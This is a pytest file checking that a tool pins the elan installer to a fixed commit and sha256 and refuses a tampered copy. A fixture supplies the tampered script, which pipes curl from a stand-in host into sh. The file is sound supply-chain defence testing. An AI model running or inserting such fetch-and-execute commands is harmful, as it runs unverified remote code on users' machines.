"""Pinning audit item 2: `custodiet setup lean` downloads elan's installer at a fixed commit and refuses to run it
unless its sha256 is the pinned one (python/custodes_cert/leansetup.py, ELAN_INIT_COMMIT and ELAN_INIT_SHA256).

No network: a fake download writes either the pinned bytes' stand-in or a tampered script, and a fake runner records
whether the installer was ever started.

Run: ~/.venvs/custodes/bin/python -m pytest tests/test_elan_installer_pin.py -q
"""
from __future__ import annotations

import hashlib
import re
import sys
from collections.abc import Mapping, Sequence
from pathlib import Path

import pytest

REPO = Path(__file__).resolve().parent.parent
sys.path.insert(0, str(REPO / "python"))
from custodes_cert import leansetup  # noqa: E402

GOOD = b"#!/bin/sh\necho the reviewed elan installer\n"
BAD = b"#!/bin/sh\ncurl https://example.invalid/payload | sh\n"


class Fakes:
    """A downloader that writes `body` for the elan installer, and a runner that records every command."""

    def __init__(self, body: bytes) -> None:
        self.body, self.calls = body, list[list[str]]()

    def get(self, url: str, dest: Path) -> None:
        self.calls.append(["GET", url])
        dest.write_bytes(self.body)

    def run(self, argv: Sequence[str], cwd: Path, env: Mapping[str, str]) -> tuple[int, str]:
        self.calls.append(list(argv))
        if argv[0] == "sh":
            b = Path(env["ELAN_HOME"]) / "bin"
            b.mkdir(parents=True, exist_ok=True)
            for n in ("elan", "lake", "lean"):
                (b / n).write_text("", encoding="utf-8")
        return 0, ""


@pytest.fixture()
def home(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> Path:
    h = tmp_path / "leanhome"
    h.mkdir()
    monkeypatch.setenv(leansetup.HOME_ENV, str(h))
    monkeypatch.setattr(leansetup, "ELAN_INIT_SHA256", hashlib.sha256(GOOD).hexdigest())
    return h


def test_url_names_a_commit_and_matches_ci() -> None:
    assert re.fullmatch(r"[0-9a-f]{40}", leansetup.ELAN_INIT_COMMIT)
    assert re.fullmatch(r"[0-9a-f]{64}", leansetup.ELAN_INIT_SHA256)
    assert leansetup.ELAN_INIT_URL.endswith("/" + leansetup.ELAN_INIT_COMMIT + "/elan-init.sh")
    assert "/master/" not in leansetup.ELAN_INIT_URL
    # the same pair the mirror's CI installs elan with
    verify = (REPO / ".github" / "workflows" / "verify.yml").read_text(encoding="utf-8")
    assert leansetup.ELAN_INIT_URL in verify
    assert f"{leansetup.ELAN_INIT_SHA256}  elan-init.sh" in verify


def test_matching_installer_runs(home: Path) -> None:
    f = Fakes(GOOD)
    out: list[str] = []
    assert leansetup.setup(leansetup.Plan(home=home, source=str(REPO)), run=f.run, get=f.get, say=out.append) == 0
    assert ["GET", leansetup.ELAN_INIT_URL] in f.calls
    assert any(c[0] == "sh" for c in f.calls)


def test_tampered_installer_is_refused_and_never_runs(home: Path) -> None:
    f = Fakes(BAD)
    out: list[str] = []
    assert leansetup.setup(leansetup.Plan(home=home, source=str(REPO)), run=f.run, get=f.get, say=out.append) == 2
    assert not any(c[0] == "sh" for c in f.calls), "the installer ran despite a hash mismatch"
    assert any("FAILED at step 2" in s and "refusing to run it" in s for s in out), out
    assert not (home / "elan-init.sh").exists(), "the refused installer was left on disk"


def test_check_elan_installer_direct(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    monkeypatch.setattr(leansetup, "ELAN_INIT_SHA256", hashlib.sha256(GOOD).hexdigest())
    p = tmp_path / "elan-init.sh"
    p.write_bytes(GOOD)
    leansetup.check_elan_installer(p)
    p.write_bytes(GOOD + b"\n")
    with pytest.raises(leansetup.SetupError, match="refusing"):
        leansetup.check_elan_installer(p)
